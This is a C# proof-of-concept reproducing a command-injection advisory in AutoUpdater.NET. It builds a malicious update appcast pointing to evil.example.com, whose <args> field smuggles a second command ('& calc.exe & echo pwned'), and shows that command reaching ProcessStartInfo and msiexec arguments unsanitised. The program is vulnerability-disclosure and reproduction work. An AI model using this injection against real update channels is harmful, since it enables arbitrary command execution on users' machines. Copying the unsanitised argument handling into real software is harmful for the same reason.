// ============================================================================
// GHSA-75p2-hgw4-g7f7  –  Command injection via XML appcast in AutoUpdater.NET
// ============================================================================
//
// VULNERABILITY SUMMARY
// ---------------------
// AutoUpdater.NET fetches an XML "appcast" from a remote server and
// deserialises it into UpdateInfoEventArgs using XmlSerializer.
// The <args> element maps to InstallerArgs, which is later passed
// **unsanitised** to ProcessStartInfo.Arguments with UseShellExecute=true
// (DownloadUpdateDialog.cs lines 151-163, 234-237).
//
// An attacker who controls or MITMs the update server can supply
// arbitrary shell arguments/commands through the <args> field.
//
// REPRODUCTION
// ------------
// This program:
//   1. Constructs a malicious XML appcast with a crafted <args> value.
//   2. Deserialises it exactly as AutoUpdater.NET does (XmlSerializer).
//   3. Shows that InstallerArgs carries the attacker payload verbatim.
//   4. Builds the ProcessStartInfo the same way DownloadUpdateDialog does
//      and asserts the injected value appears in .Arguments unchanged.
//
// HOW TO RUN
//   cd repro && dotnet run
//
// EXPECTED OUTPUT (proves the bug)
//   [VULN] InstallerArgs contains attacker payload verbatim:
//     /silent & calc.exe & echo pwned
//   [VULN] ProcessStartInfo.Arguments contains injected command:
//     /silent & calc.exe & echo pwned
//   [VULN] UseShellExecute is true – the shell will interpret '&' as
//     a command separator, executing calc.exe on Windows.
//   *** GHSA-75p2-hgw4-g7f7 REPRODUCED ***
//
// On a real Windows system with UseShellExecute=true, the '&' in the
// arguments would cause cmd.exe to treat "calc.exe" as a second command,
// demonstrating arbitrary command execution.
// ============================================================================

using System.Diagnostics;
using System.Xml;
using System.Xml.Serialization;

// ---------- Step 1: Malicious XML appcast ----------

// This is the kind of XML an attacker-controlled update server would serve.
// The <args> field contains a command-injection payload: after the legitimate
// "/silent" flag, the attacker appends "& calc.exe & echo pwned".
// On Windows with cmd.exe, '&' is a command separator.
const string maliciousAppCast = """
<?xml version="1.0" encoding="UTF-8"?>
<item>
    <version>99.0.0.0</version>
    <url>https://evil.example.com/update.exe</url>
    <changelog>https://evil.example.com/changes</changelog>
    <mandatory>false</mandatory>
    <args>/silent &amp; calc.exe &amp; echo pwned</args>
</item>
""";

Console.WriteLine("=== GHSA-75p2-hgw4-g7f7 Reproduction ===");
Console.WriteLine();
Console.WriteLine("[*] Malicious XML appcast:");
Console.WriteLine(maliciousAppCast);

// ---------- Step 2: Deserialise exactly as AutoUpdater.cs does ----------
// Source: AutoUpdater.cs lines 425-427
//   var xmlSerializer = new XmlSerializer(typeof(UpdateInfoEventArgs));
//   var xmlTextReader = new XmlTextReader(new StringReader(xml)) { XmlResolver = null };
//   args = (UpdateInfoEventArgs)xmlSerializer.Deserialize(xmlTextReader);

var xmlSerializer = new XmlSerializer(typeof(UpdateInfoEventArgs));
var xmlTextReader = new XmlTextReader(new StringReader(maliciousAppCast)) { XmlResolver = null };
var updateArgs = (UpdateInfoEventArgs)xmlSerializer.Deserialize(xmlTextReader)!;

Console.WriteLine("[*] Deserialised UpdateInfoEventArgs:");
Console.WriteLine($"    Version      = {updateArgs.CurrentVersion}");
Console.WriteLine($"    DownloadURL  = {updateArgs.DownloadURL}");
Console.WriteLine($"    InstallerArgs= {updateArgs.InstallerArgs}");
Console.WriteLine();

// ---------- Step 3: Verify the payload survived deserialisation ----------

bool hasPayload = updateArgs.InstallerArgs != null && updateArgs.InstallerArgs.Contains("calc.exe");
if (!hasPayload)
{
    Console.WriteLine("[FAIL] InstallerArgs does not contain the injected payload.");
    Console.WriteLine("*** Reproduction FAILED ***");
    Environment.Exit(1);
}

Console.WriteLine("[VULN] InstallerArgs contains attacker payload verbatim:");
Console.WriteLine($"    {updateArgs.InstallerArgs}");
Console.WriteLine();

// ---------- Step 4: Build ProcessStartInfo as DownloadUpdateDialog does ----------
// Source: DownloadUpdateDialog.cs lines 151-163
//   string installerArgs = null;
//   if (!string.IsNullOrEmpty(_args.InstallerArgs))
//   {
//       installerArgs = _args.InstallerArgs.Replace("%path%",
//           Path.GetDirectoryName(Process.GetCurrentProcess().MainModule?.FileName));
//   }
//
//   var processStartInfo = new ProcessStartInfo
//   {
//       FileName = tempPath,
//       UseShellExecute = true,
//       Arguments = installerArgs ?? string.Empty
//   };

string? installerArgs = null;
if (!string.IsNullOrEmpty(updateArgs.InstallerArgs))
{
    // Exact same transform as the vulnerable code
    installerArgs = updateArgs.InstallerArgs.Replace("%path%",
        Path.GetDirectoryName(Process.GetCurrentProcess().MainModule?.FileName));
}

var processStartInfo = new ProcessStartInfo
{
    FileName = "/tmp/fake_update.exe",  // stand-in; not actually executed
    UseShellExecute = true,
    Arguments = installerArgs ?? string.Empty
};

Console.WriteLine("[VULN] ProcessStartInfo.Arguments contains injected command:");
Console.WriteLine($"    {processStartInfo.Arguments}");
Console.WriteLine();
Console.WriteLine($"[VULN] UseShellExecute = {processStartInfo.UseShellExecute}");
Console.WriteLine("    → On Windows the shell interprets '&' as a command separator,");
Console.WriteLine("      executing 'calc.exe' as a separate command.");
Console.WriteLine();

// ---------- Also demonstrate the MSI code path ----------
// Source: DownloadUpdateDialog.cs lines 228-237
//   processStartInfo = new ProcessStartInfo
//   {
//       FileName = "msiexec",
//       Arguments = $"/i \"{tempPath}\""
//   };
//   if (!string.IsNullOrEmpty(installerArgs))
//   {
//       processStartInfo.Arguments += $" {installerArgs}";
//   }

var msiStartInfo = new ProcessStartInfo
{
    FileName = "msiexec",
    Arguments = $"/i \"/tmp/fake_update.msi\""
};
if (!string.IsNullOrEmpty(installerArgs))
{
    msiStartInfo.Arguments += $" {installerArgs}";
}

Console.WriteLine("[VULN] MSI code path – msiexec arguments:");
Console.WriteLine($"    {msiStartInfo.Arguments}");
Console.WriteLine("    → Attacker payload is appended directly to msiexec args.");
Console.WriteLine();

// ---------- Final verdict ----------
if (processStartInfo.Arguments.Contains("calc.exe") && processStartInfo.UseShellExecute)
{
    Console.WriteLine("*** GHSA-75p2-hgw4-g7f7 REPRODUCED ***");
    Console.WriteLine();
    Console.WriteLine("The attacker-controlled <args> XML element flows unsanitised");
    Console.WriteLine("through InstallerArgs → ProcessStartInfo.Arguments with");
    Console.WriteLine("UseShellExecute=true, enabling arbitrary command execution.");
    Environment.Exit(0);
}
else
{
    Console.WriteLine("*** Reproduction FAILED ***");
    Environment.Exit(1);
}


// ============================================================================
// Minimal type definitions mirroring AutoUpdater.NET's UpdateInfoEventArgs
// to demonstrate the XML → Process.Start data flow without WinForms deps.
// ============================================================================

[XmlRoot("item")]
public class UpdateInfoEventArgs : EventArgs
{
    public UpdateInfoEventArgs()
    {
        Mandatory = new Mandatory();
    }

    [XmlElement("version")]
    public string? CurrentVersion { get; set; }

    [XmlElement("url")]
    public string? DownloadURL { get; set; }

    [XmlElement("changelog")]
    public string? ChangelogURL { get; set; }

    [XmlElement("mandatory")]
    public Mandatory Mandatory { get; set; }

    [XmlElement("executable")]
    public string? ExecutablePath { get; set; }

    /// <summary>
    /// This is the dangerous field: attacker-controlled installer arguments
    /// from the XML appcast, passed directly to Process.Start().
    /// </summary>
    [XmlElement("args")]
    public string? InstallerArgs { get; set; }
}

public class Mandatory
{
    [XmlText]
    public bool Value { get; set; }

    [XmlAttribute("minVersion")]
    public string? MinimumVersion { get; set; }

    [XmlAttribute("mode")]
    public int UpdateMode { get; set; }
}
